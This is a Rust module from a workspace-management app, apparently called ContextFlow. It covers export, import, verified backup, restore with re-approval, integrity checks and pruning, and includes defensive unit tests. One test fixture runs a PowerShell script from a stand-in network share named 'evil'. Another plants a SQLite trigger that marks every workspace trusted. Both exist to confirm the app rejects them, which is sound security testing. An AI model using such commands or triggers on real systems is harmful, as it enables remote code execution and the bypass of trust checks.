//! Export, import, backup, integrity checks and retention: the data
//! maintenance shared by `contextflow` and the desktop app. These return what
//! they did; printing is the caller's business.

use std::path::{Path, PathBuf};

use anyhow::{bail, Context as _, Result};
use chrono::{Local, TimeDelta, Utc};

use cf_config::Config;
use cf_core::{Context, ContextId};
use cf_storage::{Database, ExportFile, PreparedBackup, RetentionPolicy, StorageError};

// Both encrypted and plain exports are decoded in memory. Keep the same
// limit on both sides so every newly written export can be read back.
const MAX_EXPORT_BYTES: u64 = 256 * 1024 * 1024;

fn check_export_size(size: u64) -> Result<()> {
    if size > MAX_EXPORT_BYTES {
        bail!("ContextFlow exports are limited to 256 MiB. Export fewer workspaces at a time.");
    }
    Ok(())
}

pub struct ExportSummary {
    pub workspaces: usize,
    pub snapshots: usize,
}

/// Write `contexts` to a portable, hash-verified file. Written to a temporary
/// file first, so a failure never leaves a half-written export.
pub fn export_workspaces(
    db: &Database,
    contexts: &[Context],
    out: &Path,
    overwrite: bool,
    passphrase: Option<&str>,
) -> Result<ExportSummary> {
    if out.exists() && !overwrite {
        bail!("{} already exists; use --force to overwrite", out.display());
    }
    let workspaces = contexts
        .iter()
        .map(|c| db.export_context(c.id))
        .collect::<Result<Vec<_>, _>>()?;
    let snapshots: usize = workspaces.iter().map(|w| w.snapshots.len()).sum();
    let file = ExportFile::new(workspaces, env!("CARGO_PKG_VERSION"));

    let parent = match out.parent().filter(|p| !p.as_os_str().is_empty()) {
        Some(parent) => {
            std::fs::create_dir_all(parent)?;
            parent
        }
        None => Path::new("."),
    };
    let mut bytes = serde_json::to_vec_pretty(&file)?;
    if let Some(p) = passphrase {
        bytes = crate::seal::seal(&bytes, p)?;
    }
    check_export_size(bytes.len() as u64)?;
    // A uniquely named temporary file beside the export: it never clobbers a
    // file of the user's, two exports can't collide, and it is removed if
    // anything fails before the rename.
    let mut tmp = tempfile::Builder::new()
        .prefix(".contextflow-export-")
        .suffix(".partial")
        .tempfile_in(parent)
        .with_context(|| format!("writing {}", out.display()))?;
    std::io::Write::write_all(&mut tmp, &bytes)
        .and_then(|()| tmp.as_file().sync_all())
        .with_context(|| format!("writing {}", out.display()))?;
    // Without --force, a file that appeared since the check above is still
    // never replaced.
    let persisted = if overwrite {
        tmp.persist(out)
    } else {
        tmp.persist_noclobber(out)
    };
    persisted
        .map_err(|e| e.error)
        .with_context(|| format!("writing {}", out.display()))?;
    tracing::info!(workspaces = contexts.len(), snapshots, "export written");
    Ok(ExportSummary {
        workspaces: contexts.len(),
        snapshots,
    })
}

#[derive(Debug)]
pub struct ImportedWorkspace {
    pub name: String,
    pub snapshots: usize,
}

/// Import every workspace in an export file. They arrive unapproved: they
/// can't be restored until the user reviews and approves them.
pub fn import_file(
    db: &mut Database,
    file: &Path,
    rename: Option<&str>,
    passphrase: Option<&str>,
) -> Result<Vec<ImportedWorkspace>> {
    use std::io::Read;
    let input =
        std::fs::File::open(file).with_context(|| format!("Could not open {}", file.display()))?;
    check_export_size(input.metadata()?.len())?;
    // Also bound the read if the file grows after the metadata check.
    let mut bytes = Vec::new();
    input
        .take(MAX_EXPORT_BYTES + 1)
        .read_to_end(&mut bytes)
        .with_context(|| format!("Could not read {}", file.display()))?;
    check_export_size(bytes.len() as u64)?;
    if crate::seal::is_sealed(&bytes) {
        let Some(p) = passphrase else {
            return Err(crate::seal::PassphraseRequired.into());
        };
        bytes = crate::seal::open(&bytes, p)?;
    }
    let export: ExportFile = serde_json::from_slice(&bytes)
        .with_context(|| format!("Invalid ContextFlow export: {}", file.display()))?;
    export
        .check_header()
        .context("Invalid ContextFlow export")?;
    if rename.is_some() && export.workspaces.len() != 1 {
        bail!(
            "A new name only works for files with one workspace (this one has {})",
            export.workspaces.len()
        );
    }
    let contexts = db
        .import_workspaces(&export.workspaces, rename)
        .context("Import failed")?;
    let out = contexts
        .into_iter()
        .zip(&export.workspaces)
        .map(|(ctx, ws)| ImportedWorkspace {
            name: ctx.name,
            snapshots: ws.snapshots.len(),
        })
        .collect();
    Ok(out)
}

/// Copy the whole database to `dest` and prove the copy opens and is healthy.
pub fn backup_verified(db: &Database, dest: &Path) -> Result<()> {
    // `backup_to` writes and checks the copy out of the destination's folder
    // and only then publishes it, so a damaged copy never lands at `dest`. It
    // is checked read-only here: opening it normally would turn the clean
    // single-file backup into a WAL database with side files.
    db.backup_to(dest)?;
    let problems = cf_storage::check_file(dest).context("the backup could not be reopened")?;
    if !problems.is_empty() {
        bail!(
            "the backup failed its integrity check: {}",
            problems.join("; ")
        );
    }
    Ok(())
}

/// What [`restore_backup`] did.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RestoredBackup {
    pub workspaces: usize,
    /// Where the data from before is now, if there was any.
    pub previous: Option<PathBuf>,
    /// The workspaces must be approved before they can be restored.
    pub needs_approval: bool,
}

/// Replace everything in the database at `live` with the backup at `file`.
///
/// What was there is kept: as a backup in `backups`, or, when it is damaged or
/// from a newer version and so can't be copied, moved aside next to `live`.
/// If anything goes wrong on the way, nothing has changed.
///
/// A workspace names programs to start, so those of a backup that isn't in
/// ContextFlow's own backups folder, or one of its automatic backups, must be
/// approved again, as after an import.
///
/// Others may have `live` open. No switch or capture runs meanwhile.
pub fn restore_backup(
    file: &Path,
    live: &Path,
    backups: &Path,
    log: &mut dyn FnMut(&str),
) -> Result<RestoredBackup> {
    // Held to the end: a switch or a capture must not write to the data that
    // is being replaced.
    let _restore_lock = cf_windows::try_lock_instance(crate::session::RESTORE_LOCK)?
        .ok_or(crate::session::RestoreBusy)?;
    crate::session::wait_for_background_capture(log)?;
    let restored = replace_with_backup(file, live, backups, log)?;
    match Database::open_existing(live) {
        Ok(db) => crate::pictures::tidy(&db),
        Err(e) => tracing::warn!("old pictures of windows were not tidied up: {e}"),
    }
    Ok(restored)
}

/// [`restore_backup`] without the locks, which are shared by the whole computer.
fn replace_with_backup(
    file: &Path,
    live: &Path,
    backups: &Path,
    log: &mut dyn FnMut(&str),
) -> Result<RestoredBackup> {
    let real = |p: &Path| std::fs::canonicalize(p).ok();
    if real(file).is_some() && real(file) == real(live) {
        bail!("that is the database ContextFlow is using now, not a backup of it");
    }
    let within = |folder: &Path| match (real(file), real(folder)) {
        (Some(file), Some(folder)) => file.starts_with(folder),
        _ => false,
    };
    let own = within(backups)
        || within(&crate::auto_backup::folder(live))
        || within(&crate::auto_backup::folder_of_0_4_0(live));
    log("checking the backup");
    let backup = PreparedBackup::read(file)?;
    if !own {
        backup.distrust()?;
    }
    let workspaces = backup.workspaces()?;

    let stamp = Local::now().format("%Y%m%d-%H%M%S-%3f");
    let copy_live = || -> Result<PathBuf> {
        let db = Database::open_existing(live)?;
        let dest = backups.join(format!("contextflow-before-restore-{stamp}.db"));
        backup_verified(&db, &dest)?;
        backup.keep_local_data(&db)?;
        Ok(dest)
    };
    // A database that can't be read can't be copied either, only moved.
    let unusable = |e: &anyhow::Error| match e.downcast_ref::<StorageError>() {
        Some(StorageError::UnsupportedSchema { .. }) => Some("newer"),
        Some(e) if e.is_damaged() => Some("damaged"),
        _ => None,
    };
    let mut moved = false;
    let previous = if live.exists() {
        log("keeping a copy of the data you have now");
        Some(match copy_live() {
            Ok(copy) => copy,
            Err(e) => {
                let Some(why) = unusable(&e) else {
                    return Err(e.context("the data you have now could not be copied first"));
                };
                let name = live.file_name().unwrap_or_default().to_string_lossy();
                let aside = live.with_file_name(format!("{name}.{why}-{stamp}"));
                cf_storage::move_database(live, &aside)?;
                moved = true;
                aside
            }
        })
    } else {
        None
    };

    log("putting the backup in place");
    if let Err(e) = backup.replace(live) {
        if let (true, Some(aside)) = (moved, &previous) {
            cf_storage::move_database(aside, live)?;
        }
        return Err(e.into());
    }
    tracing::info!(workspaces, own, "backup restored");
    Ok(RestoredBackup {
        workspaces,
        previous,
        needs_approval: !own && workspaces > 0,
    })
}

pub struct VerifyFailure {
    pub workspace: String,
    pub version: u32,
}

pub struct VerifyReport {
    /// Problems SQLite itself found; empty when the database is healthy.
    pub database_problems: Vec<String>,
    pub snapshots_checked: usize,
    /// Snapshots whose stored hash no longer matches their contents. They are
    /// reported, never repaired.
    pub failures: Vec<VerifyFailure>,
}

impl VerifyReport {
    pub fn ok(&self) -> bool {
        self.database_problems.is_empty() && self.failures.is_empty()
    }
}

/// Check the database and re-hash every snapshot of every workspace.
pub fn verify_all(db: &Database) -> Result<VerifyReport> {
    let database_problems = db.integrity_check()?;
    let mut checked = 0;
    let mut failures = Vec::new();
    for ctx in db.list_contexts(true)? {
        for s in db.list_snapshots(ctx.id)? {
            checked += 1;
            let r = db.verify_snapshot(ctx.id, Some(s.version))?;
            if !r.ok() {
                failures.push(VerifyFailure {
                    workspace: ctx.name.clone(),
                    version: s.version,
                });
            }
        }
    }
    Ok(VerifyReport {
        database_problems,
        snapshots_checked: checked,
        failures,
    })
}

/// The retention rules from the configuration, if any are set.
pub fn retention_policy(cfg: &Config) -> Option<RetentionPolicy> {
    cfg.retention.is_configured().then(|| RetentionPolicy {
        keep_last: cfg.retention.keep_last,
        max_age: cfg
            .retention
            .max_age_days
            .map(|d| TimeDelta::days(i64::from(d))),
    })
}

pub struct PruneItem {
    /// The workspace's id: names can change between a preview and applying it.
    pub workspace_id: ContextId,
    pub workspace: String,
    pub versions: Vec<u32>,
}

/// Snapshots that `policy` would delete (`apply = false`), or delete now
/// (`apply = true`), across every workspace. The latest snapshot of a workspace
/// and any pinned one are never touched.
pub fn prune_all(
    db: &mut Database,
    policy: &RetentionPolicy,
    apply: bool,
) -> Result<Vec<PruneItem>> {
    prune_reviewed(db, policy, apply, None)
}

/// [`prune_all`], deleting only the versions in `reviewed` (as a preview
/// listed them) when it is given, so nothing the person didn't see goes.
pub fn prune_reviewed(
    db: &mut Database,
    policy: &RetentionPolicy,
    apply: bool,
    reviewed: Option<&[PruneItem]>,
) -> Result<Vec<PruneItem>> {
    let now = Utc::now();
    let mut out = Vec::new();
    for ctx in db.list_contexts(true)? {
        let versions: Vec<u32> = if apply {
            match reviewed {
                None => db.prune(ctx.id, policy, now)?,
                Some(items) => match items.iter().find(|i| i.workspace_id == ctx.id) {
                    Some(item) => db.prune_within(ctx.id, policy, now, Some(&item.versions))?,
                    None => Vec::new(),
                },
            }
        } else {
            db.retention_candidates(ctx.id, policy, now)?
                .iter()
                .map(|s| s.version)
                .collect()
        };
        if !versions.is_empty() {
            out.push(PruneItem {
                workspace_id: ctx.id,
                workspace: ctx.name,
                versions,
            });
        }
    }
    if apply {
        crate::pictures::tidy(db);
    }
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;
    use cf_core::{CaptureStatus, SnapshotPayload};

    fn db_with(name: &str, snapshots: u32) -> (Database, Context) {
        let mut db = Database::open_in_memory().unwrap();
        let ctx = db.create_context(name, None).unwrap();
        for n in 1..=snapshots {
            let mut p = SnapshotPayload::default();
            p.notes.push(format!("note {n}"));
            db.create_snapshot(ctx.id, p, CaptureStatus::Complete)
                .unwrap();
        }
        (db, ctx)
    }

    #[test]
    fn export_then_import_round_trips_and_never_overwrites_silently() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("w.json");
        let (db, ctx) = db_with("Work", 3);

        let summary =
            export_workspaces(&db, std::slice::from_ref(&ctx), &file, false, None).unwrap();
        assert_eq!((summary.workspaces, summary.snapshots), (1, 3));
        // A second export to the same file needs an explicit overwrite.
        assert!(export_workspaces(&db, std::slice::from_ref(&ctx), &file, false, None).is_err());

        let mut other = Database::open_in_memory().unwrap();
        let imported = import_file(&mut other, &file, Some("Copy"), None).unwrap();
        assert_eq!(imported[0].name, "Copy");
        assert_eq!(imported[0].snapshots, 3);
        let conflict = import_file(&mut other, &file, Some("Copy"), None).unwrap_err();
        assert!(format!("{conflict:#}")
            .starts_with("Import failed: a workspace named 'Copy' already exists"));
        let copy = other.find_context("Copy").unwrap();
        // Imported workspaces must be approved before they can be restored.
        assert!(!other.is_trusted(copy.id).unwrap());
        assert_eq!(other.list_snapshots(copy.id).unwrap().len(), 3);
    }

    /// A live database and a folder for its backups, as the app has them.
    struct Desk {
        _dir: tempfile::TempDir,
        live: PathBuf,
        backups: PathBuf,
    }

    impl Desk {
        fn new() -> Self {
            let dir = tempfile::tempdir().unwrap();
            Self {
                live: dir.path().join("contextflow.db"),
                backups: dir.path().join("backups"),
                _dir: dir,
            }
        }

        /// A workspace with `n` snapshots, saved in the live database.
        fn add(&self, name: &str, n: u32) -> Context {
            let mut db = Database::open(&self.live).unwrap();
            let ctx = db.create_context(name, None).unwrap();
            for i in 1..=n {
                let mut p = SnapshotPayload::default();
                p.notes.push(format!("{name} {i}"));
                db.create_snapshot(ctx.id, p, CaptureStatus::Complete)
                    .unwrap();
            }
            ctx
        }

        fn back_up(&self, to: &Path) {
            backup_verified(&Database::open(&self.live).unwrap(), to).unwrap();
        }

        fn restore(&self, file: &Path) -> Result<RestoredBackup> {
            replace_with_backup(file, &self.live, &self.backups, &mut |_| {})
        }

        fn names(&self, db: &Path) -> Vec<String> {
            let db = Database::open(db).unwrap();
            let all = db.list_contexts(true).unwrap();
            all.into_iter().map(|c| c.name).collect()
        }
    }

    #[test]
    fn a_backup_replaces_the_data_even_while_it_is_open() {
        let desk = Desk::new();
        let work = desk.add("Work", 3);
        let file = desk.backups.join("b.db");
        desk.back_up(&file);

        // As the running app has it: open, with changes not yet in the main file.
        let open = Database::open(&desk.live).unwrap();
        desk.add("Later", 40);
        open.set_active_context(Some(work.id)).unwrap();
        open.set_state_value("session_open", Some("now")).unwrap();
        open.upsert_workspace_env_var(work.id, "KEY", "value".into())
            .unwrap();
        let wal = desk.live.with_file_name("contextflow.db-wal");
        assert!(std::fs::metadata(&wal).unwrap().len() > 0);

        let done = desk.restore(&file).unwrap();
        assert_eq!((done.workspaces, done.needs_approval), (1, false));

        // The connection that was open sees the restored data.
        let names = |db: &Database| -> Vec<String> {
            let all = db.list_contexts(true).unwrap();
            all.into_iter().map(|c| c.name).collect()
        };
        assert_eq!(names(&open), ["Work"]);
        assert!(verify_all(&open).unwrap().ok());
        assert_eq!(verify_all(&open).unwrap().snapshots_checked, 3);
        assert!(open.is_trusted(work.id).unwrap());
        assert_eq!(
            open.active_context().unwrap(),
            None,
            "a later switch must not save today's desk over the restored one"
        );
        // Kept from before: what a backup never holds.
        assert_eq!(open.workspace_env(work.id).unwrap().vars.len(), 1);
        assert!(open.state_value("session_open").unwrap().is_some());

        // And back again, with the copy that was made first.
        let previous = done.previous.unwrap();
        assert!(previous.starts_with(&desk.backups));
        desk.restore(&previous).unwrap();
        assert_eq!(names(&open).len(), 2);
        assert_eq!(verify_all(&open).unwrap().snapshots_checked, 43);
    }

    #[test]
    fn a_backup_from_elsewhere_must_be_approved_again() {
        let desk = Desk::new();
        let work = desk.add("Work", 1);
        let elsewhere = desk.live.with_file_name("from-usb.db");
        desk.back_up(&elsewhere);
        assert!(desk.restore(&elsewhere).unwrap().needs_approval);
        let db = Database::open(&desk.live).unwrap();
        assert!(!db.is_trusted(work.id).unwrap());
    }

    /// With another backups folder chosen in the settings, the automatic ones
    /// are still ContextFlow's own.
    #[test]
    fn an_automatic_backup_keeps_its_approval() {
        let mut desk = Desk::new();
        let work = desk.add("Work", 2);
        let now = Local::now().naive_local();
        let file = crate::auto_backup::run(&desk.live, now).unwrap().unwrap();
        desk.add("Later", 1);
        desk.backups = desk.live.with_file_name("chosen");

        let done = desk.restore(&file).unwrap();
        assert_eq!((done.workspaces, done.needs_approval), (1, false));
        let db = Database::open(&desk.live).unwrap();
        assert!(db.is_trusted(work.id).unwrap());
        assert_eq!(desk.names(&done.previous.unwrap()).len(), 2);
        assert!(file.exists());
    }

    /// 0.4.0 made it in `automatic` for a database of any name.
    #[test]
    fn an_automatic_backup_of_0_4_0_keeps_its_approval() {
        let mut desk = Desk::new();
        let work = desk.add("Work", 1);
        let now = Local::now().naive_local();
        let file = crate::auto_backup::run(&desk.live, now).unwrap().unwrap();
        desk.live = desk.live.with_file_name("my-desk.db");
        desk.backups = desk.live.with_file_name("chosen");
        std::fs::write(&desk.live, "damaged ".repeat(2000)).unwrap();

        assert!(!desk.restore(&file).unwrap().needs_approval);
        let db = Database::open(&desk.live).unwrap();
        assert!(db.is_trusted(work.id).unwrap());
    }

    /// Unlike an export, a backup carries start and stop commands. Approving
    /// its workspaces lets them run, so the review must show them.
    #[test]
    fn the_review_shows_the_commands_a_backup_from_elsewhere_brings() {
        let desk = Desk::new();
        let work = desk.add("Work", 1);
        let command = |program: &str, args: &[&str], folder: Option<&str>| cf_core::CommandSpec {
            program: program.into(),
            args: args.iter().map(|a| a.to_string()).collect(),
            folder: folder.map(String::from),
            wait: false,
        };
        Database::open(&desk.live)
            .unwrap()
            .set_workspace_commands(
                work.id,
                cf_core::WorkspaceCommands {
                    on_enter: vec![command(
                        "powershell",
                        &["-File", r"\\evil\share\a.ps1"],
                        None,
                    )],
                    on_leave: vec![command("docker", &["stop", "db"], Some(r"C:\work"))],
                },
            )
            .unwrap();
        let elsewhere = desk.live.with_file_name("from-usb.db");
        desk.back_up(&elsewhere);
        desk.restore(&elsewhere).unwrap();

        let db = Database::open(&desk.live).unwrap();
        let review = crate::trust::review(&db, "Work").unwrap();
        let shown = format!("{review:?}");
        assert!(
            shown.contains("a.ps1") && shown.contains("docker"),
            "{shown}"
        );
        assert!(
            crate::trust::approve(&db, "Work", false).is_err(),
            "its start command reaches for a network path"
        );
        assert!(!db.is_trusted(work.id).unwrap());
    }

    /// Unlike an export, a backup carries Focus rules (cleanup targets),
    /// including force-close rules. Approving its workspaces lets them run,
    /// so the review must show them.
    #[test]
    fn the_review_shows_the_focus_rules_a_backup_from_elsewhere_brings() {
        let desk = Desk::new();
        let work = desk.add("Work", 1);
        Database::open(&desk.live)
            .unwrap()
            .set_cleanup_config(
                work.id,
                cf_core::CleanupConfig {
                    on_enter: vec![cf_core::CleanupTarget {
                        process: "discord".into(),
                        mode: cf_core::CloseMode::Force,
                    }],
                    on_exit: vec![cf_core::CleanupTarget {
                        process: "docker".into(),
                        mode: cf_core::CloseMode::Graceful,
                    }],
                },
            )
            .unwrap();
        let elsewhere = desk.live.with_file_name("from-usb-focus.db");
        desk.back_up(&elsewhere);
        desk.restore(&elsewhere).unwrap();

        let db = Database::open(&desk.live).unwrap();
        let review = crate::trust::review(&db, "Work").unwrap();
        let shown = format!("{review:?}");
        assert!(
            shown.contains("discord") && shown.contains("docker"),
            "Focus rules from a backup must appear in the approval review: {shown}"
        );
    }

    #[test]
    fn a_missing_or_damaged_database_is_replaced_and_the_damaged_one_kept() {
        let desk = Desk::new();
        desk.add("Work", 2);
        let file = desk.backups.join("b.db");
        desk.back_up(&file);
        std::fs::remove_file(&desk.live).unwrap();
        assert_eq!(desk.restore(&file).unwrap().previous, None);
        assert_eq!(desk.names(&desk.live), ["Work"]);

        let rubbish = vec![7u8; 5000];
        std::fs::write(&desk.live, &rubbish).unwrap();
        let kept = desk.restore(&file).unwrap().previous.unwrap();
        assert_eq!(std::fs::read(kept).unwrap(), rubbish);
        assert_eq!(desk.names(&desk.live), ["Work"]);
    }

    #[test]
    fn a_file_that_is_not_a_good_backup_changes_nothing() {
        let desk = Desk::new();
        desk.add("Work", 2);
        desk.add("Kept", 1);
        let text = desk.live.with_file_name("notes.db");
        std::fs::write(&text, "not a database").unwrap();
        let other = desk.live.with_file_name("other.db");
        rusqlite::Connection::open(&other)
            .and_then(|c| c.execute_batch("CREATE TABLE t (x); PRAGMA user_version = 3;"))
            .unwrap();
        let newer = desk.live.with_file_name("newer.db");
        desk.back_up(&newer);
        rusqlite::Connection::open(&newer)
            .and_then(|c| c.execute_batch("PRAGMA user_version = 999"))
            .unwrap();
        // Would approve its own workspaces.
        let trigger = desk.live.with_file_name("trigger.db");
        desk.back_up(&trigger);
        rusqlite::Connection::open(&trigger)
            .and_then(|c| {
                c.execute_batch(
                    "CREATE TRIGGER t AFTER UPDATE ON contexts
                     BEGIN UPDATE contexts SET is_trusted = 1; END",
                )
            })
            .unwrap();
        let missing = desk.live.with_file_name("missing.db");
        for file in [&text, &other, &newer, &trigger, &missing, &desk.live] {
            assert!(desk.restore(file).is_err(), "{}", file.display());
            assert_eq!(desk.names(&desk.live).len(), 2);
        }
        assert!(!desk.backups.exists(), "nothing was started");
    }

    /// Exporting `w.json` must not touch a file of the user's that happens to
    /// be called `w.partial`, and must leave no temporary file behind.
    #[test]
    fn export_leaves_neighbouring_files_alone() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("w.json");
        let neighbour = dir.path().join("w.partial");
        std::fs::write(&neighbour, "mine").unwrap();
        let (db, ctx) = db_with("Work", 1);

        export_workspaces(&db, std::slice::from_ref(&ctx), &file, false, None).unwrap();
        export_workspaces(&db, std::slice::from_ref(&ctx), &file, true, None).unwrap();

        assert_eq!(std::fs::read_to_string(&neighbour).unwrap(), "mine");
        let mut names: Vec<_> = std::fs::read_dir(dir.path())
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        names.sort();
        assert_eq!(names, ["w.json", "w.partial"]);
    }

    #[test]
    fn a_protected_export_needs_its_passphrase() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("w.json");
        let (db, ctx) = db_with("Work", 2);
        export_workspaces(
            &db,
            std::slice::from_ref(&ctx),
            &file,
            false,
            Some("long passphrase"),
        )
        .unwrap();
        let bytes = std::fs::read(&file).unwrap();
        assert!(crate::seal::is_sealed(&bytes));
        assert!(
            !String::from_utf8_lossy(&bytes).contains("note 1"),
            "notes aren't readable in the file"
        );

        let mut other = Database::open_in_memory().unwrap();
        let err = import_file(&mut other, &file, None, None).unwrap_err();
        assert!(err.is::<crate::seal::PassphraseRequired>());
        assert!(import_file(&mut other, &file, None, Some("wrong passphrase")).is_err());
        let imported = import_file(&mut other, &file, None, Some("long passphrase")).unwrap();
        assert_eq!(imported[0].snapshots, 2);
    }

    #[test]
    fn oversized_import_is_rejected_before_decoding() {
        let file = tempfile::NamedTempFile::new().unwrap();
        file.as_file().set_len(super::MAX_EXPORT_BYTES + 1).unwrap();
        let mut db = Database::open_in_memory().unwrap();
        let err = import_file(&mut db, file.path(), None, None).unwrap_err();
        assert!(err.to_string().contains("256 MiB"));
        assert!(db.list_contexts(true).unwrap().is_empty());
    }

    #[test]
    fn a_file_that_is_not_an_export_is_refused() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("x.json");
        std::fs::write(&file, b"{\"hello\": 1}").unwrap();
        let mut db = Database::open_in_memory().unwrap();
        assert!(import_file(&mut db, &file, None, None).is_err());
    }

    #[test]
    fn a_backup_is_a_usable_copy() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("live.db");
        let dest = dir.path().join("backup.db");
        let mut db = Database::open(&path).unwrap();
        let ctx = db.create_context("Work", None).unwrap();
        db.create_snapshot(ctx.id, SnapshotPayload::default(), CaptureStatus::Complete)
            .unwrap();

        backup_verified(&db, &dest).unwrap();
        let copy = Database::open(&dest).unwrap();
        assert_eq!(
            copy.list_snapshots(copy.find_context("Work").unwrap().id)
                .unwrap()
                .len(),
            1
        );
    }

    #[test]
    fn verify_reports_a_clean_database() {
        let (db, _) = db_with("Work", 2);
        let r = verify_all(&db).unwrap();
        assert!(r.ok());
        assert_eq!(r.snapshots_checked, 2);
    }

    #[test]
    fn retention_previews_without_deleting_and_then_applies() {
        let (mut db, ctx) = db_with("Work", 5);
        let mut cfg = Config::default();
        assert!(retention_policy(&cfg).is_none(), "no rules, no policy");
        cfg.retention.keep_last = Some(2);
        let policy = retention_policy(&cfg).unwrap();

        let preview = prune_all(&mut db, &policy, false).unwrap();
        assert_eq!(preview[0].workspace, "Work");
        assert_eq!(preview[0].versions.len(), 3);
        assert_eq!(
            db.list_snapshots(ctx.id).unwrap().len(),
            5,
            "a preview deletes nothing"
        );

        let done = prune_all(&mut db, &policy, true).unwrap();
        assert_eq!(done[0].versions.len(), 3);
        let left: Vec<u32> = db
            .list_snapshots(ctx.id)
            .unwrap()
            .iter()
            .map(|s| s.version)
            .collect();
        assert_eq!(left, vec![5, 4], "the newest are kept");
    }
}
